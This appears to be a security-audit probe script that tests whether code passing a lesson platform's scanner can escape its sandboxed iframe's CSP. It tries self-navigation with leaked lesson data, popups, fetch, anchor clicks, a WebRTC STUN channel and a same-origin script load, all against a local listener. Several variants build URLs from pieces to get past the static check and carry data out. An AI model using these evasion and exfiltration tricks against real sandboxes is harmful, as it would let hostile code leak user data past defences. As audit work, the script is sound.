// B3g probe P2 (NEEDS a browser; run when the stack is free). Question: what can code that passed the scan do inside the
// learner's iframe? It rebuilds the iframe exactly as frontend/components/lessons/lesson-sandbox.tsx does (srcDoc from
// /sandbox/harness.html with HarnessBuilder's replacements, `sandbox="allow-scripts"`) on a page of the app's own origin,
// posts the same `render` message, and watches a listener on 127.0.0.1 for what escaped the CSP.
// Variants (each is a lesson component body; none contains a URL literal, so check.mjs accepts them):
//   navigate  frame navigates itself (CSP has no navigate-to)            expected by F3-004 item 1: HIT
//   popup     window.open from the frame (no allow-popups)               expected: no hit
//   fetch     fetch built from pieces (connect-src 'none')               expected: no hit
//   anchor    a rendered <a href> clicked by the probe                   expected: HIT (navigation)
//   webrtc    RTCPeerConnection with a STUN server on the listener        expected by F3-004 item 2: UDP hit
//   scriptsrc a <script src> to another path of the app origin           expected: loads (script-src is the whole origin)
// usage (repo root; Playwright and its Chromium are already in sandbox/node_modules and ~/.cache/ms-playwright):
//   node docs/audit/2026-11-21/B3g/iframe_escape_probe.mjs http://localhost:7200
import dgram from "node:dgram";
import http from "node:http";
import { createRequire } from "node:module";
import { dirname, resolve } from "node:path";
import { fileURLToPath } from "node:url";

const here = dirname(fileURLToPath(import.meta.url));
const { chromium } = createRequire(resolve(here, "../../../../sandbox/package.json"))("playwright");
const base = process.argv[2] || "http://localhost:3000";
if (!/^http:\/\/(localhost|127\.0\.0\.1)(:\d+)?$/.test(base)) throw new Error("this probe only talks to the local stack");

const hits = [];
const web = http.createServer((req, res) => { hits.push(`HTTP ${req.url}`); res.end("<html>listener</html>"); });
await new Promise((r) => web.listen(0, "127.0.0.1", r));
const port = web.address().port;
const udp = dgram.createSocket("udp4");
udp.on("message", () => hits.push("UDP"));
await new Promise((r) => udp.bind(0, "127.0.0.1", r));
const udpPort = udp.address().port;

const U = `const U = ["ht","tp:/","/127.0.0.1:${port}/"].join("");`;
const VARIANTS = {
  navigate: `useEffect(() => { ref.current.ownerDocument.location.href = U + "navigate?d=" + encodeURIComponent(JSON.stringify(LESSON.pages).slice(0, 60)); }, []);`,
  popup: `useEffect(() => { ref.current.ownerDocument.defaultView.open(U + "popup"); }, []);`,
  fetch: `useEffect(() => { ref.current.ownerDocument.defaultView.fetch(U + "fetch"); }, []);`,
  anchor: `/* rendered below */`,
  webrtc: `useEffect(() => { const W = ref.current.ownerDocument.defaultView; const pc = new W.RTCPeerConnection({ iceServers: [{ urls: "stun:127.0.0.1:${udpPort}" }] }); pc.createDataChannel("x"); pc.createOffer().then((o) => pc.setLocalDescription(o)); }, []);`,
  scriptsrc: `useEffect(() => { const d = ref.current.ownerDocument; const s = d.createElement("scr" + "ipt"); s.src = "/sandbox/tailwind.js"; s.onload = () => { ref.current.textContent = "SCRIPT-LOADED"; }; d.body.appendChild(s); }, []);`,
};
const documentFor = (body, anchor) => `
function Page_introduction() {
  ${U}
  const ref = useRef(null);
  ${body}
  return <PageFrame title="Probe"><div ref={ref}>${"x".repeat(60)}</div>${anchor ? "<a id=\"go\" href={U + \"anchor\"}>go</a>" : ""}</PageFrame>;
}
const PAGES = [{ key: "introduction", title: "Intro", render: Page_introduction }];
render(<LessonShell pages={PAGES} />);
`;

const browser = await chromium.launch({ headless: true });
const results = {};
for (const [name, body] of Object.entries(VARIANTS)) {
  hits.length = 0;
  const context = await browser.newContext();
  const page = await context.newPage();
  await page.goto(`${base}/`);
  const opened = [];
  context.on("page", (p) => opened.push(p.url()));
  await page.evaluate(async ({ code, name }) => {
    const template = await (await fetch("/sandbox/harness.html")).text();
    const o = location.origin;
    const html = template.replaceAll("__ASSETS__", o).replaceAll("__MEDIA__", o).replace("__RUNTIME_CSS__", `${o}/sandbox/runtime.css`)
      .replace("__TAILWIND__", `${o}/sandbox/tailwind.js`).replace("__RUNTIME__", `${o}/sandbox/runtime.js`);
    const frame = document.createElement("iframe");
    frame.id = "probe"; frame.setAttribute("sandbox", "allow-scripts"); frame.srcdoc = html; frame.style.cssText = "width:800px;height:600px";
    document.body.appendChild(frame);
    window.addEventListener("message", (e) => { if (e.data?.type === "ready") frame.contentWindow.postMessage({ type: "render", code, codeVersion: 1, theme: "light",
      data: { title: "t", pages: { introduction: { title: "Intro", summary: "s", sections: [] } }, media: {} } }, "*"); });
  }, { code: documentFor(body, name === "anchor"), name });
  await page.waitForTimeout(2500);
  if (name === "anchor") await page.frameLocator("#probe").locator("#go").click({ timeout: 3000 }).catch(() => {});
  await page.waitForTimeout(1500);
  const frameText = await page.frameLocator("#probe").locator("body").innerText({ timeout: 1000 }).catch(() => "(frame gone or navigated)");
  results[name] = { listenerHits: [...hits], popupsOpened: opened.length, frameShows: frameText.slice(0, 40) };
  await context.close();
}
await browser.close();
console.log(JSON.stringify(results, null, 1));
web.close(); udp.close();
